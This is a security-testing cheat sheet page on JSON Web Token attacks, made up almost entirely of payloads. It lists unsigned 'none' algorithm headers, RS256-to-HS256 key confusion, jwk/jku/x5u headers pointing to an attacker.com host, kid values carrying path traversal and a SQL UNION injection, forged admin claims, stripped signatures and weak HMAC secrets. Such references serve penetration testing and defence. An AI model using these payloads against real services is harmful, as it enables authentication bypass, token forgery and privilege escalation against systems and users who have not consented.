---
title: JWT Attacks
description: >-
  JSON Web Token checks for signature validation, key selection, and claim
  enforcement weaknesses.
icon: key
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# JWT Attacks

## JWT Attack Payloads — Cheat Sheet

{% hint style="info" %}
**What are JWT attacks?**

JWT attacks abuse unsafe assumptions made while parsing or validating a signed token. Common failure points include accepted algorithms, attacker-controlled key references, weak signing keys, and claims that are trusted without verification.
{% endhint %}

<details open>

<summary>Algorithm Handling</summary>

{% code title="Unsigned-token header" overflow="wrap" %}
```json
{"alg":"none","typ":"JWT"}
```
{% endcode %}

{% code title="Capitalized unsigned algorithm" overflow="wrap" %}
```json
{"alg":"None","typ":"JWT"}
```
{% endcode %}

{% code title="Uppercase unsigned algorithm" overflow="wrap" %}
```json
{"alg":"NONE","typ":"JWT"}
```
{% endcode %}

{% code title="Mixed-case unsigned algorithm" overflow="wrap" %}
```json
{"alg":"nOnE","typ":"JWT"}
```
{% endcode %}

{% code title="RS256-to-HS256 key confusion" overflow="wrap" %}
```text
{"alg":"HS256","typ":"JWT"} signed with RSA public key
```
{% endcode %}

{% code title="RS384-to-HS384 key confusion" overflow="wrap" %}
```text
{"alg":"HS384","typ":"JWT"} signed with RS384 public key
```
{% endcode %}

</details>

<details open>

<summary>Header-Supplied Keys</summary>

{% code title="Embedded symmetric JWK" overflow="wrap" %}
```json
{"alg":"HS256","typ":"JWT","jwk":{"kty":"oct","k":"<attacker-key>"}}
```
{% endcode %}

{% code title="External JWKS location" overflow="wrap" %}
```json
{"alg":"RS256","typ":"JWT","jku":"https://attacker.com/.well-known/jwks.json"}
```
{% endcode %}

{% code title="External certificate location" overflow="wrap" %}
```json
{"alg":"RS256","typ":"JWT","x5u":"https://attacker.com/key.crt"}
```
{% endcode %}

{% code title="KID path traversal value" overflow="wrap" %}
```json
{"alg":"HS256","typ":"JWT","kid":"../../dev/null"}
```
{% endcode %}

{% code title="KID SQL expression" overflow="wrap" %}
```json
{"alg":"HS256","typ":"JWT","kid":"key' UNION SELECT 'secret'--"}
```
{% endcode %}

</details>

<details open>

<summary>Claim Changes</summary>

{% code title="Privileged subject and role" overflow="wrap" %}
```json
{"sub":"admin","role":"admin","iat":...}
```
{% endcode %}

{% code title="Long-lived expiration" overflow="wrap" %}
```json
{"exp":9999999999}
```
{% endcode %}

{% code title="Subject and email mismatch" overflow="wrap" %}
```json
{"sub":"victim","email":"attacker@evil.com"}
```
{% endcode %}

{% code title="Issuer substitution" overflow="wrap" %}
```json
{"iss":"trusted-issuer"}
```
{% endcode %}

{% code title="Audience substitution" overflow="wrap" %}
```json
{"aud":"admin-panel"}
```
{% endcode %}

</details>

<details open>

<summary>Signature Validation</summary>

{% code title="Two-part compact token" overflow="wrap" %}
```text
eyJ...eyJ... (no signature part)
```
{% endcode %}

{% code title="Padded empty signature" overflow="wrap" %}
```text
eyJ...eyJ...AA==
```
{% endcode %}

{% code title="Empty HMAC secret" overflow="wrap" %}
```text
Sign with empty string as secret
```
{% endcode %}

{% code title="Common HMAC secrets" overflow="wrap" %}
```text
Sign with "secret", "password", "123456"
```
{% endcode %}

</details>

